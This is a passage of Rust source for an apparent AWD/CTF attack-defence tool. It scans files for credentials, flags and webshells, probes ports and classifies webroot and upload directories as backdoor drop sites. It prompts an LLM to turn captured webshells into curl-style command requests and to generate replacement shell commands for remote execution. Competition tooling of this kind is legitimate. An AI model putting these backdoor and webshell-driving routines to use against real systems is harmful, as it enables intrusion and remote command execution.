                let now = now_ms();
                serde_json::json!({
                    "profile_id": profile.profile_id,
                    "round": {
                        "current": r.current_round(now),
                        "next_boundary_ms": r.next_boundary_ms(now),
                        "duration_secs": r.duration_secs,
                        "raw_start": r.raw_start,
                    }
                })
            }
        })
    }
}

// ---------------------------------------------------------------------------
// 纯函数辅助
// ---------------------------------------------------------------------------

/// 议题相对路径 → 绝对路径（绝对形态直通；相对形态拼扫描根——空根时
/// 相对路径读取会诚实失败）。
fn issue_abs_path(root: &str, rel: &str) -> PathBuf {
    if rel.starts_with('/') || rel.contains(':') {
        PathBuf::from(rel)
    } else {
        PathBuf::from(root).join(rel)
    }
}

/// 议题 + 内容 → 研判候选（建议/证据从合并规则集按 rule_id 回查；内容
/// 已由调用方复核指纹）。
fn candidate_from_issue(
    issue: &crate::model::Issue,
    rules: &MergedRules,
    config: &EngineConfig,
    content: &str,
    md5: String,
) -> Candidate {
    let rule = rules.compiled.iter().find(|r| r.rule.id == issue.rule_id);
    let (excerpt, excerpt_truncated) = make_excerpt(content, config.judge.excerpt_bytes as usize);
    Candidate {
        issue_id: issue.issue_id.clone(),
        rel: issue.path.clone(),
        md5,
        layer: issue.layer.clone(),
        rule_id: issue.rule_id.clone(),
        suggestion: rule
            .and_then(|r| r.rule.suggestion.clone())
            .unwrap_or_default(),
        evidence: rule
            .and_then(|r| r.first_hit_evidence(content, config.judge.evidence_snippet_cap)),
        excerpt,
        excerpt_truncated,
    }
}

/// 提示词内容截取（字节帽 + 字符边界安全 + 截断注记）。
fn make_excerpt(content: &str, cap_bytes: usize) -> (String, bool) {
    if content.len() <= cap_bytes {
        return (content.to_string(), false);
    }
    let mut end = cap_bytes.min(content.len());
    while end > 0 && !content.is_char_boundary(end) {
        end -= 1;
    }
    (content[..end].to_string(), true)
}

/// 组装进提示词的 excerpt（截断时加诚实注记行）。
fn prompt_excerpt(excerpt: &str, truncated: bool) -> String {
    if truncated {
        format!("{excerpt}\n（内容已按上限截断——研判基于截取部分）")
    } else {
        excerpt.to_string()
    }
}

// ---------------------------------------------------------------------------
// 侦察与服务面探测（批次 B 纯函数支撑）
// ---------------------------------------------------------------------------

/// 探测并发帽（共享开发机纪律——批量网络操作不放大负载）。
const PROBE_CONCURRENCY: usize = 4;
/// 侦察敏感命中帽（单轮快照内——超大命中面截断注记）。
const RECON_SENSITIVE_CAP: usize = 400;
/// diff 展示列表截断（总数权威）。
const RECON_DIFF_DISPLAY_CAP: usize = 100;
/// 敏感 snippet 字符帽（脱敏后的行上下文定位线索）。
const RECON_SNIPPET_CAP: usize = 120;

// ---------------------------------------------------------------------------
// 执行通道与动作全集（批次三 A——单发执行循环 + 数据驱动动作）
// ---------------------------------------------------------------------------

/// 单发执行命令字符帽（经入口执行的命令不是脚本转储仓库）。
const EXEC_CMD_CHARS_CAP: usize = 8192;
/// 单发执行缺省总超时（秒；调用方可调 1..=60）。
const EXEC_DEFAULT_TIMEOUT_SECS: u64 = 15;
/// 动作运行史保留帽（数据目录文件数——超限裁最旧；流水线运行史同规）。
const ACTION_RUNS_CAP: usize = 200;
/// 运行记录单步输出字符帽（历史落档面——现场响应已有 64KB 体帽）。
const ACTION_STEP_OUTPUT_CAP: usize = 2048;
/// 流水线扇出单次目标帽（单契约 × ≤N 目标——大批量拆批发）。
const PIPE_FANOUT_CAP: usize = 16;

// ---------------------------------------------------------------------------
// 后门生成与缴获利用（批次 E 纯函数与帽面）
// ---------------------------------------------------------------------------

/// 语言包模板文件名（<config>/language/<lang>/bd.tmpl——单一真相源）。
const BD_TEMPLATE_FILE: &str = "bd.tmpl";
/// 模板渲染后字节帽（b64 后 ≤5462 字符——写入命令进 EXEC_CMD_CHARS_CAP 帽内）。
const BD_TEMPLATE_RENDER_BYTES_CAP: usize = 4 * 1024;
/// 读回探活字节数（base64 后恰 24 字符——输出帽 2048 内余量充足）。
const BD_PROBE_BYTES: usize = 16;
/// 落点评估展示行帽（总数权威）。
const BD_SITE_EVAL_ROWS_CAP: usize = 32;
/// 目标侧命令解释器词表。
const BD_SHELL_SH: &str = "sh";
const BD_SHELL_CMD: &str = "cmd";
const BD_SHELLS: [&str; 2] = [BD_SHELL_SH, BD_SHELL_CMD];
/// 落点分类词表（机械规则段名——小写比对）。
const BD_CLASS_WEBROOT: &str = "webroot";
const BD_CLASS_WRITABLE: &str = "writable";
const BD_CLASS_TMP: &str = "tmp";
const BD_WEBROOT_SEGS: [&str; 9] = [
    "www", "html", "htdocs", "public", "wwwroot", "webapps", "web", "publish", "app",
];
const BD_WRITABLE_SEGS: [&str; 12] = [
    "upload",
    "uploads",
    "file",
    "files",
    "attach",
    "attachment",
    "data",
    "media",
    "static",
    "download",
    "asset",
    "assets",
];
const BD_TMP_SEGS: [&str; 4] = ["tmp", "temp", "cache", "session"];
/// 利用候选缴获内容截取字符帽（提示词供给面——语料不是整站镜像）。
const LEVERAGE_EXCERPT_CHARS_CAP: usize = 4096;
/// 利用候选 LLM 预算（lane=small 杂务链——短输出结构化候选）。
const LEVERAGE_MAX_TOKENS: u64 = 1024;
const LEVERAGE_TIMEOUT_MS: u64 = 60_000;
/// AI 代班臂预算（§2.4 成本帽：单代班轮——lane=small 短输出单命令）。
const TAKEOVER_MAX_TOKENS: u64 = 512;
const TAKEOVER_TIMEOUT_MS: u64 = 60_000;

/// AI 代班提示词（§2.4 备用方式臂）：输入=步骤契约+失败现场，输出=单条
/// 替代命令（首行非空文本——不带解释不带围栏）。
fn takeover_prompt(s: &crate::model::PipeStep, last: &PipeRunStep) -> String {
    let args_brief: Vec<String> = s.args.iter().map(|(k, v)| format!("{k}={v}")).collect();
    format!(
        "你是攻防演练流水线的单步代班助手。下述步骤经声明降级链穷尽仍失败：\
请依据步骤意图与失败现场，生成一条可直接在远端执行通道（shell）运行的替代命令。\
只输出命令本身（单行，不带解释、不带代码围栏、不带引号包裹）；若无替代思路，输出 NOIDEA。\n\n\
[步骤] id={} title={} kind={} args: {}\n\
[失败现场] attempts={} ok={} expect_ok={} code={:?} error={:?}\n\
[输出片段（截断）] {}",
        s.step_id,
        s.title,
        s.kind,
        args_brief.join("; "),
        last.attempts,
        last.ok,
        last.expect_ok,
        last.code,
        last.error,
        last.output.chars().take(600).collect::<String>()
    )
}

/// AI 代班输出解析：剥 markdown 代码围栏后取首个非空行；NOIDEA / 空 = None
/// （诚实停步告警，不猜）。
fn takeover_parse_cmd(raw: &str) -> Option<String> {
    let stripped = raw
        .lines()
        .filter(|l| !l.trim().starts_with("```"))
        .collect::<Vec<_>>()
        .join("\n");
    let cmd = stripped
        .lines()
        .map(str::trim)
        .find(|l| !l.is_empty())
        .map(|l| l.to_string())?;
    if cmd == "NOIDEA" || cmd.chars().count() > 2048 {
        return None;
    }
    Some(cmd)
}

/// 诊断 AI 臂预算（§2.4 成本帽：单诊断轮——lane=small 结构化短输出）。
const DIAG_MAX_TOKENS: u64 = 1024;
const DIAG_TIMEOUT_MS: u64 = 90_000;
/// 单步 output 进诊断提示词的截断帽（首坏步现场同帽）。
const DIAG_STEP_OUT_CHARS: usize = 600;

/// 诊断提示词（§2.4 AI 接入点：输入=流水线记录全步概览+首坏步现场；
/// 输出=JSON 结论）。提案红线写进契约文本：只出修订 JSON，不假定会被
/// 自动应用——插件侧永不落契约文件。
fn diag_prompt(run_desc: &str, steps_desc: &str, first_bad_desc: &str) -> String {
    format!(
        "攻防演练流水线失败诊断助手。输入=流水线记录（全步概览+首坏步现场）。只输出一个 JSON 对象，不带围栏不带解释不带多余键：\n{{\"root_cause\":\"根因假设（一句话中文）\",\"proposal_kind\":\"data\"或\"code\",\"proposal_pipe\":null或修订后的完整契约JSON,\"advice\":\"给操作员的一句建议\"}}\n规则：\n1. proposal_kind=\"data\"：数据级可修（参数/超时/降级链/expect 断言调整）——proposal_pipe 给修订后的完整契约 JSON（pipe_id 等标识字段保持不变）；\n2. proposal_kind=\"code\"：需要改代码才能修——proposal_pipe 给 null；不确定时按 \"code\" 处理（诚实不猜）；\n3. proposal_pipe 只是你建议的草稿，由人工评审后手动执行，不会被自动应用。\n\n流水线：{run_desc}\n\n全步概览：\n{steps_desc}\n\n首坏步现场：\n{first_bad_desc}"
    )
}

/// 诊断结论解析：剥代码围栏后取首 `{` 到尾 `}` 的 JSON；root_cause 非空
/// 且 proposal_kind 在词表（data/code）才算可解析——缺任一 = None（机械
/// 结论直出，不猜）。kind=data 时 proposal_pipe 须为对象或缺席。
fn diag_parse(raw: &str) -> Option<serde_json::Value> {
    let stripped = raw
        .lines()
        .filter(|l| !l.trim().starts_with("```"))
        .collect::<Vec<_>>()
        .join("\n");
    let a = stripped.find('{')?;
    let b = stripped.rfind('}')?;
    if b <= a {
        return None;
    }
    let v: serde_json::Value = serde_json::from_str(&stripped[a..=b]).ok()?;
    let rc = v.get("root_cause").and_then(|x| x.as_str())?;
    if rc.trim().is_empty() {
        return None;
    }
    let kind = v.get("proposal_kind").and_then(|x| x.as_str())?;
    match kind {
        "data" => {
            if let Some(pp) = v.get("proposal_pipe")
                && !pp.is_null()
                && !pp.is_object()
            {
                return None;
            }
        }
        "code" => {}
        _ => return None,
    }
    Some(v)
}

/// 全步概览投影（机械/AI 臂同源——同一份紧凑文本进提示词与落档）。
fn diag_steps_desc(steps: &[crate::model::PipeRunStep]) -> String {
    steps
        .iter()
        .map(|s| {
            format!(
                "- {}（{}）ok={} expect_ok={} attempts={}{}",
                s.step_id,
                s.kind,
                s.ok,
                s.expect_ok,
                s.attempts,
                if s.taken_over {
                    " taken_over=AI代班"
                } else {
                    ""
                }
            )
        })
        .collect::<Vec<_>>()
        .join("\n")
}

/// 首坏步现场投影（exit code / error 原文 / output 截断）。
fn diag_first_bad_desc(s: &crate::model::PipeRunStep) -> String {
    let out: String = s.output.chars().take(DIAG_STEP_OUT_CHARS).collect();
    let mut lines = vec![
        format!("步骤 {}（{}）", s.step_id, s.kind),
        format!(
            "code={}",
            s.code.map(|c| c.to_string()).unwrap_or_else(|| "-".into())
        ),
    ];
    if let Some(e) = &s.error {
        lines.push(format!("error: {e}"));
    }
    lines.push(format!("output（前 {DIAG_STEP_OUT_CHARS} 字）: {out}"));
    lines.join("\n")
}

/// 复盘 AI 臂预算（§2.4 成本帽：一次赛后叙事——lane=small 纯文本短输出）。
const RECAP_MAX_TOKENS: u64 = 700;
const RECAP_TIMEOUT_MS: u64 = 90_000;
/// 叙事字符截断帽（纯文本直出——不解析不判分，只供人读）。
const RECAP_NARRATIVE_CHARS_CAP: usize = 2000;

/// 复盘提示词（§2.4 AI 接入点：输入=机械统计 JSON；输出=纯文本叙事，
/// 事后非实时）。只基于给定数字——不编造未提及的事实。
fn recap_prompt(stats_json: &str) -> String {
    format!(
        "攻防演练赛后复盘助手。输入=本场演练的机械统计 JSON（议题/结论分布/得分物/缴获/流水线成功率/规则命中/用量）。输出一段不超过 500 字的中文复盘叙事（纯文本，不用 JSON 不用列表符号）：指出整体节奏、亮点与短板各一到两点、下一场可执行的一条改进建议。只基于给定数字，不编造未提及的事实。\n\n统计 JSON：\n{stats_json}"
    )
}

/// 战报导出的台账目录照搬（只读复制 .json 平文件；read_dir 结果显式排序
/// 消平台字典序差异；非 .json/.tmp 破损文件诚实跳过注记）。返回复制数。
fn copy_json_dir(src: &std::path::Path, dst: &std::path::Path, notes: &mut Vec<String>) -> usize {
    let rd = match std::fs::read_dir(src) {
        Ok(rd) => rd,
        Err(_) => return 0,
    };
    let mut names: Vec<std::ffi::OsString> =
        rd.filter_map(|e| e.ok()).map(|e| e.file_name()).collect();
    names.sort();
    let mut n = 0usize;
    for name in names {
        let lossy = name.to_string_lossy();
        if !lossy.ends_with(".json") || lossy.ends_with(".tmp") {
            continue;
        }
        let sp = src.join(&name);
        if !sp.is_file() {
            continue;
        }
        match std::fs::copy(&sp, dst.join(&name)) {
            Ok(_) => n += 1,
            Err(e) => notes.push(format!("照搬跳过 {}：{e}", sp.display())),
        }
    }
    n
}

/// 目录落点分类（bd_site_eval 机械规则内核）：段名小写比对三词表——
/// webroot > writable > tmp 段级优先，类从不同段累计；返回 (类集, 命中段)。
fn bd_class_dir(dir: &str) -> (Vec<&'static str>, Vec<String>) {
    let mut classes: Vec<&'static str> = Vec::new();
    let mut matched = Vec::new();
    for seg in dir.split('/') {
        let s = seg.to_ascii_lowercase();
        let hit: Option<&'static str> = if BD_WEBROOT_SEGS.contains(&s.as_str()) {
            Some(BD_CLASS_WEBROOT)
        } else if BD_WRITABLE_SEGS.contains(&s.as_str()) {
            Some(BD_CLASS_WRITABLE)
        } else if BD_TMP_SEGS.contains(&s.as_str()) {
            Some(BD_CLASS_TMP)
        } else {
            None
        };
        if let Some(c) = hit {
            if !classes.contains(&c) {
                classes.push(c);
            }
            matched.push(seg.to_string());
        }
    }
    (classes, matched)
}

/// 利用候选提示词组装（全自造文本——clean-room 纪律）。缴获名/形态 +
/// 内容截取 + 可选站点基址；输出契约 = 严格 JSON 七字段。
fn leverage_prompt(name: &str, kind: &str, excerpt: &str, url: Option<&str>) -> String {
    let mut s = String::new();
    s.push_str("## 任务\n");
    s.push_str(
        "你是安全赛事（AWD/CTF）攻击面分析助手。下方是缴获的文件内容（可能是\
        webshell/后门/源码）。给出调用它的利用请求候选，只输出一个 JSON 对象，\
        不要输出任何其他文本或代码围栏。\n\n",
    );
    if let Some(u) = url {
        s.push_str(&format!("## 站点基址（候选 url 字段以此为基）\n{u}\n\n"));
    }
    s.push_str("## 缴获内容\n");
    s.push_str(&format!("文件名: {name}\n形态: {kind}\n"));
    s.push_str("--- 内容截取 ---\n");
    s.push_str(excerpt);
    s.push_str("\n--- 截取结束 ---\n\n");
    s.push_str("## 输出格式（严格 JSON，字段齐全）\n");
    s.push_str(
        r#"{"title":"候选标题（≤128字符）","method":"GET或POST","url":"调用地址（给基址时用基址拼；否则写 <入口地址待补>）","headers":{},"body_template":"请求体模板（GET 则空串；触发参数形如 gc=<命令>）","trigger_template":"触发模板（一行 curl/浏览器操作形态）","reason":"一句话依据（指明内容中哪个参数/入口支撑本候选）"}"#,
    );
    s
}

/// LLM 候选解析（宽容提取首尾大括号 + 字段钳位；失败 = None → 机械兜底）。
fn leverage_parse(raw: &str, name: &str, url: Option<&str>) -> Option<serde_json::Value> {
    let candidate = match (raw.find('{'), raw.rfind('}')) {
        (Some(a), Some(b)) if b > a => &raw[a..=b],
        _ => return None,
    };
    let v: serde_json::Value = serde_json::from_str(candidate).ok()?;
    let g = |k: &str| -> Option<String> {
        v.get(k)
            .and_then(|x| x.as_str())
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
    };
    let title = g("title").map(|s| s.chars().take(128).collect::<String>())?;
    let method = g("method")
        .map(|m| http_client::normalize_method(&m))
        .transpose()
        .ok()?
        .unwrap_or_else(|| "GET".to_string());
    // url 允许空/缺席（空 = 落到操作员基址，见 url_final）——不按必填处理。
    let cand_url = v
        .get("url")
        .and_then(|x| x.as_str())
        .map(|s| s.trim().chars().take(512).collect::<String>())
        .unwrap_or_default();
    let body = g("body_template").unwrap_or_default();
    if body.chars().count() > LEVERAGE_EXCERPT_CHARS_CAP {
        return None;
    }
    let mut headers = serde_json::Map::new();
    if let Some(m) = v.get("headers").and_then(|x| x.as_object()) {
        for (k, val) in m.iter().take(16) {
            if let Some(sv) = val.as_str() {
                headers.insert(
                    k.chars().take(64).collect::<String>(),
                    serde_json::json!(sv.chars().take(256).collect::<String>()),
                );
            }
        }
    }
    let trigger = g("trigger_template").map(|s| s.chars().take(512).collect::<String>())?;
    let reason = g("reason").map(|s| s.chars().take(256).collect::<String>())?;
    let url_final = match url {
        Some(u) if cand_url.is_empty() || cand_url.contains("待补") => u.to_string(),
        _ => cand_url,
    };
    Some(serde_json::json!({
        "title": title,
        "method": method,
        "url": url_final,
        "headers": headers,
        "body_template": body,
        "trigger_template": trigger,
        "reason": reason,
        "capture_name": name,
    }))
}

/// 机械兜底候选（已知形态直出零 LLM）：从缴获内容机械抠触发参数名
/// （`$_REQUEST/POST/GET['x']` / `Request("x")` / `Request["x"]` 三形态——
/// 逐段扫描不引正则），抠到 = POST 体 `<param>=<命令>` 形态候选；抠不到 =
/// 通用占位候选（参数名待人工修订）。候选只给引用不自动执行。
fn leverage_mechanical(
    name: &str,
    content: &str,
    url: Option<&str>,
) -> (serde_json::Value, String) {
    // 参数名抠取（三形态共一遍扫描——引号两种 + 双引号变体）。
    let mut param: Option<String> = None;
    for (open, close) in [("['", "']"), ("[\"", "\"]"), ("(", ")")] {
        for sig in ["$_REQUEST", "$_POST", "$_GET", "Request"] {
            let mut from = 0usize;
            while let Some(i) = content[from..].find(sig) {
                let abs = from + i + sig.len();
                let rest = &content[abs.min(content.len())..];
                let rest_trim = rest.trim_start();
                if let Some(inner) = rest_trim.strip_prefix(open)
                    && let Some(j) = inner.find(close)
                {
                    // 括号形态 `("x")` 引号在开闭括号内——提取后剥配对
                    // 引号再校验（方括号形态 open/close 已含引号，剥空串
                    // 无副作用）。
                    let cand = inner[..j]
                        .trim()
                        .trim_matches(['"', '\''])
                        .trim()
                        .to_string();
                    let ident_ok = !cand.is_empty()
                        && cand.chars().count() <= 64
                        && cand.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
                    if ident_ok {
                        param = Some(cand);
                        break;
                    }
                }
                from = abs;
                if from >= content.len() {
                    break;
                }
            }
            if param.is_some() {
                break;
            }
        }
        if param.is_some() {
            break;
        }
    }
    let url_final = url.unwrap_or("<入口地址待补>");
    let (method, body, trigger, reason) = match &param {
        Some(p) => (
            "POST",
            format!("{p}=<命令>"),
            format!("curl -s -X POST -d '{p}=<命令>' '{url_final}'"),
            format!("内容中识别到触发参数 {p}——机械直出候选（操作员修订后使用）"),
        ),
        None => (
            "GET",
            String::new(),
            format!("curl -s '{url_final}'"),
            "未识别到触发参数——通用占位候选（参数名/命令位按缴获内容人工修订）".to_string(),
        ),
    };
    let cand = serde_json::json!({
        "title": format!("利用候选（机械兜底）：{name}"),
        "method": method,
        "url": url_final,
        "headers": {},
        "body_template": body,
        "trigger_template": trigger,
        "reason": reason,
        "capture_name": name,
    });
    (cand, crate::model::leverage_source::MECHANICAL.to_string())
}

/// 扫描根解析（start_scan 与 recon_run 共享单一真相源）：档案默认根声明
/// → 归一化 → 白名单（空 = 不限）→ 存在性。
fn resolve_scan_root(profile: &Profile, config: &EngineConfig) -> Result<String, String> {
    let root = profile.scan_root_default.as_deref().ok_or_else(|| {
        format!(
            "档案 {} 未声明 environment.扫描根默认——补档案数据文件后重试",
            profile.profile_id
        )
    })?;
    let root_norm = root.replace('\\', "/");
    if !config.scan.root_whitelist.is_empty() {
        let ok = config.scan.root_whitelist.iter().any(|w| {
            let w = w.replace('\\', "/");
            let w = w.trim_end_matches('/');
            root_norm == w || root_norm.starts_with(&format!("{w}/"))
        });
        if !ok {
            return Err(format!(
                "扫描根 {root_norm} 不在配置白名单内（config.json scan.root_whitelist）"
            ));
        }
    }
    if !PathBuf::from(&root_norm).is_dir() {
        return Err(format!("扫描根不存在或不是目录: {root_norm}"));
    }
    Ok(root_norm)
}

/// 表条目匹配类型域校验（未知类型 = 表损坏——静默不命中是陷阱面）。
fn validate_marker_type(t: &str, ctx: &str) -> Result<(), String> {
    const KNOWN: &[&str] = &[
        marker_match_type::PATH_EQUALS,
        marker_match_type::PATH_CONTAINS,
        marker_match_type::SUFFIX,
        marker_match_type::FILENAME_REGEX,
        marker_match_type::DIR_SEGMENT,
        marker_match_type::CONTENT_REGEX,
        marker_match_type::RESPONSE_HEADER,
    ];
    if !KNOWN.contains(&t) {
        return Err(format!("侦察表匹配类型未知: {t}（{ctx}）"));
    }
    Ok(())
}

fn validate_marker_table(t: &ReconMarkerTable) -> Result<(), String> {
    for m in &t.markers {
        validate_marker_type(&m.match_.type_, &format!("指纹 {} {}", m.kind, m.name))?;
    }
    Ok(())
}

fn validate_sensitive_table(t: &SensitiveTable) -> Result<(), String> {
    const KNOWN_KINDS: &[&str] = &[
        sensitive_kind::CREDENTIAL,
        sensitive_kind::FLAG,
        sensitive_kind::WEBSHELL,
    ];
    for c in &t.checks {
        if !KNOWN_KINDS.contains(&c.kind.as_str()) {
            return Err(format!(
                "检查单类别未知: {}（{}）——表损坏（允许 credential|flag|webshell）",
                c.kind, c.reason
            ));
        }
        validate_marker_type(&c.match_.type_, &format!("检查单 {} {}", c.kind, c.reason))?;
    }
    Ok(())
}

/// 表条目匹配子句求值（recon 面；response_header 不进本函数——调用方
/// 跳过该行；未知类型在表装载期已 loud 拒）。
fn marker_matches(
    m: &crate::model::MarkerMatch,
    rel: &str,
    file_name: &str,
    content: &str,
    re: Option<&Regex>,
) -> bool {
    match m.type_.as_str() {
        marker_match_type::PATH_EQUALS => rel == m.value,
        marker_match_type::PATH_CONTAINS => rel.contains(&m.value),
        marker_match_type::SUFFIX => rel.to_lowercase().ends_with(&m.value.to_lowercase()),
        marker_match_type::FILENAME_REGEX => re.is_some_and(|r| r.is_match(file_name)),
        marker_match_type::DIR_SEGMENT => rel.split('/').any(|seg| seg == m.value),
        marker_match_type::CONTENT_REGEX => re.is_some_and(|r| r.is_match(content)),
        _ => false,
    }
}

/// 敏感内容命中的脱敏截断片段（明文敏感值不进快照——命中段替换 `***`，
/// 保留行上下文定位线索）。
fn masked_snippet(content: &str, re: &Regex, cap_chars: usize) -> Option<String> {
    let m = re.find(content)?;
    let line_start = content[..m.start()].rfind('\n').map(|i| i + 1).unwrap_or(0);
    let line_end = content[m.end()..]
        .find('\n')
        .map(|i| m.end() + i)
        .unwrap_or(content.len());
    let mut line = content[line_start..line_end].to_string();
    let s = m.start() - line_start;
    let e = m.end() - line_start;
    line.replace_range(s..e, "***");
    let mut out = line.trim().to_string();
    if out.chars().count() > cap_chars {
        out = out.chars().take(cap_chars).collect::<String>() + "…";
    }
    Some(out)
}

/// 侦察行走（批次 B）：与扫描 walk 同纪律（BFS 显式排序、不跟符号链接、
/// 排除前缀、文件数帽、单文件帽），产出面不同——file_lines diff 基料 +
/// 指纹/敏感检查单命中。急停不闸（只读分析零 LLM 零外写）。指纹按
/// （kind,name）只记首个证据路径；敏感每文件每检查至多一命中，总量帽内。
fn recon_walk(
    snap: &mut ReconSnapshot,
    profile: &Profile,
    config: &EngineConfig,
    markers: &[crate::model::ReconMarker],
    checks: &[crate::model::SensitiveCheck],
) -> Result<(), String> {
    // 预编译正则（索引对齐；编译失败 loud——种子表损坏的一种）。
    let mut marker_regex: Vec<Option<Regex>> = Vec::with_capacity(markers.len());
    for m in markers {
        marker_regex.push(match m.match_.type_.as_str() {
            marker_match_type::FILENAME_REGEX | marker_match_type::CONTENT_REGEX => Some(
                Regex::new(&m.match_.value)
                    .map_err(|e| format!("指纹标记正则编译失败 [{} {}]: {e}", m.kind, m.name))?,
            ),
            _ => None,
        });
    }
    let mut check_regex: Vec<Option<Regex>> = Vec::with_capacity(checks.len());
    for c in checks {
        check_regex.push(match c.match_.type_.as_str() {
            marker_match_type::FILENAME_REGEX | marker_match_type::CONTENT_REGEX => Some(
                Regex::new(&c.match_.value)
                    .map_err(|e| format!("敏感检查正则编译失败 [{}]: {e}", c.reason))?,
            ),
            _ => None,
        });
    }
    let header_rows = markers
        .iter()
        .filter(|m| m.match_.type_ == marker_match_type::RESPONSE_HEADER)
        .count();
    if header_rows > 0 {
        snap.notes.push(format!(
            "{header_rows} 行 response_header 指标本面跳过（批次 C 入口探活消费）"
        ));
    }
    let mut fp_seen: std::collections::HashSet<(String, String)> = Default::default();
    let mut skipped_too_big = 0usize;
    let mut excluded_count = 0usize;
    let mut noted_symlink = false;
    let mut sensitive_capped = false;
    let mut queue: VecDeque<(PathBuf, u64)> = VecDeque::new();
    queue.push_back((PathBuf::from(&snap.root), 0));
    let root = PathBuf::from(&snap.root);
    'outer: while let Some((dir, depth)) = queue.pop_front() {
        let Ok(rd) = std::fs::read_dir(&dir) else {
            snap.notes.push(format!(
                "目录不可读（跳过）: {}",
                crate::model::norm_rel(&dir)
            ));
            continue;
        };
        snap.dirs_seen += 1;
        snap.depth_reached = snap.depth_reached.max(depth);
        let mut entries: Vec<std::fs::DirEntry> = rd.filter_map(|e| e.ok()).collect();
        entries.sort_by_key(|e| e.file_name());
        for entry in entries {
            let Ok(ft) = entry.file_type() else { continue };
            let path = entry.path();
            if ft.is_symlink() {
                if !noted_symlink {
                    snap.notes.push("含符号链接——不跟（安全纪律）".to_string());
                    noted_symlink = true;
                }
                continue;
            }
            if ft.is_dir() {
                queue.push_back((path, depth + 1));
                continue;
            }
            // 文件数帽（0 = 不限）——诚实停（truncated 注记面）。
            if config.scan.max_files > 0 && snap.files_seen >= config.scan.max_files {
                snap.truncated = true;
                snap.notes.push(format!(
                    "文件数帽触顶（{}）——结构摘要不完整（truncated）",
                    config.scan.max_files
                ));
                break 'outer;
            }
            snap.files_seen += 1;
            let rel_full = match path.strip_prefix(&root) {
                Ok(p) => crate::model::norm_rel(p),
                Err(_) => continue,
            };
            if is_excluded(&rel_full, &profile.exclude_prefixes) {
                excluded_count += 1;
                continue;
            }
            let size = entry.metadata().map(|m| m.len()).unwrap_or(u64::MAX);
            if size > config.scan.max_file_bytes {
                skipped_too_big += 1;
                continue;
            }
            let bytes = match std::fs::read(&path) {
                Ok(b) => b,
                Err(_) => {
                    snap.notes.push(format!("文件不可读（跳过）: {rel_full}"));
                    continue;
                }
            };
            let md5 = crate::model::md5_hex(&bytes);
            snap.file_lines.push(format!("{rel_full}\t{size}\t{md5}"));
            // 指纹/敏感匹配只在文本投影上做（lossy——二进制噪声不炸）。
            let content = String::from_utf8_lossy(&bytes);
            let file_name = path.file_name().and_then(|n| n.to_str()).unwrap_or("");
            for (i, m) in markers.iter().enumerate() {
                if m.match_.type_ == marker_match_type::RESPONSE_HEADER {
                    continue;
                }
                let key = (m.kind.clone(), m.name.clone());
                if fp_seen.contains(&key) {
                    continue;
                }
                if marker_matches(
                    &m.match_,
                    &rel_full,
                    file_name,
                    &content,
                    marker_regex[i].as_ref(),
                ) {
                    fp_seen.insert(key);
                    snap.fingerprint.push(FingerprintHit {
                        kind: m.kind.clone(),
                        name: m.name.clone(),
                        evidence: rel_full.clone(),
                    });
                }
            }
            if snap.sensitive.len() < RECON_SENSITIVE_CAP {
                for (i, c) in checks.iter().enumerate() {
                    if !marker_matches(
                        &c.match_,
                        &rel_full,
                        file_name,
                        &content,
                        check_regex[i].as_ref(),
                    ) {
                        continue;
                    }
                    let snippet = match (&c.match_.type_, check_regex[i].as_ref()) {
                        (t, Some(re)) if *t == marker_match_type::CONTENT_REGEX => {
                            masked_snippet(&content, re, RECON_SNIPPET_CAP)
                        }
                        _ => None,
                    };
                    snap.sensitive.push(SensitiveHit {
                        kind: c.kind.clone(),
                        reason: c.reason.clone(),
                        path: rel_full.clone(),
                        snippet,
                    });
                    if snap.sensitive.len() >= RECON_SENSITIVE_CAP {
                        sensitive_capped = true;
                        break;
                    }
                }
            }
        }
    }
    if sensitive_capped {
        snap.notes.push(format!(
            "敏感命中帽触顶（{RECON_SENSITIVE_CAP}）——剩余文件不再过检查单"
        ));
    }
    if skipped_too_big > 0 {
        snap.notes.push(format!(
            "{} 个文件超单文件帽（{}B）跳过——不进结构摘要与检查单",
            skipped_too_big, config.scan.max_file_bytes
        ));
    }
    if excluded_count > 0 {
        snap.notes
            .push(format!("{excluded_count} 个路径命中档案排除前缀跳过"));
    }
    Ok(())
}

/// 快照 diff（file_lines 三集比对，BTreeMap 保序确定性）。行形态
/// `rel\tsize\tmd5`——changed 判定 = 同 rel 整行不同（md5 主判，size 变
/// 必然连带行异）。展示列表截断 RECON_DIFF_DISPLAY_CAP、总数权威。
fn diff_snapshots(baseline: &ReconSnapshot, recon: &ReconSnapshot) -> ReconDiff {
    let parse = |lines: &[String]| -> std::collections::BTreeMap<String, String> {
        lines
            .iter()
            .filter_map(|l| l.split_once('\t'))
            .map(|(rel, rest)| (rel.to_string(), rest.to_string()))
            .collect()
    };
    let base_map = parse(&baseline.file_lines);
    let recon_map = parse(&recon.file_lines);
    let mut d = ReconDiff {
        baseline_id: baseline.recon_id.clone(),
        recon_id: recon.recon_id.clone(),
        baseline_created_ms: baseline.created_ms,
        recon_created_ms: recon.created_ms,
        ..Default::default()
    };
    for (rel, rest) in &recon_map {
        match base_map.get(rel) {
            None => {
                d.added_total += 1;
                if d.added.len() < RECON_DIFF_DISPLAY_CAP {
                    d.added.push(rel.clone());
                }
            }
            Some(prev) if prev != rest => {
                d.changed_total += 1;
                if d.changed.len() < RECON_DIFF_DISPLAY_CAP {
                    d.changed.push(rel.clone());
                }
            }
            Some(_) => {}
        }
    }
    for rel in base_map.keys() {
        if !recon_map.contains_key(rel) {
            d.removed_total += 1;
            if d.removed.len() < RECON_DIFF_DISPLAY_CAP {
                d.removed.push(rel.clone());
            }
        }
    }
    d.tree_changed = d.added_total + d.removed_total + d.changed_total > 0;
    d
}

/// 单端口探测（infallible：失败面全部落 status）。连接 = 分离线程直连 +
/// 预算窗收答案——**不走 TcpStream::connect_timeout**：Windows std 怪癖
/// （rust-lang/rust#79924）使其对一切失败（含拒连）回报 TimedOut，closed
/// 态在该平台不可达；且部分机器形态下 loopback RST 普遍延迟秒级，主路径
/// 会烧满预算还拿不到答案。拒连（RST）= closed（服务明确拒绝）；连接
/// 成功 = open（banner 尽力面）；预算耗尽/其他错误 = filtered（状态不
/// 明）。连接线程分离不参与 join（丢弃型端口 OS 层 ~21s 自灭，有界泄漏，
/// 不拖慢探测轮）。
fn probe_one(ip: std::net::IpAddr, fam: &ProbeFamily, connect_ms: u64, grace_ms: u64) -> ProbeRow {
    let addr = std::net::SocketAddr::new(ip, fam.port);
    let t0 = std::time::Instant::now();
    let (tx, rx) = std::sync::mpsc::channel();
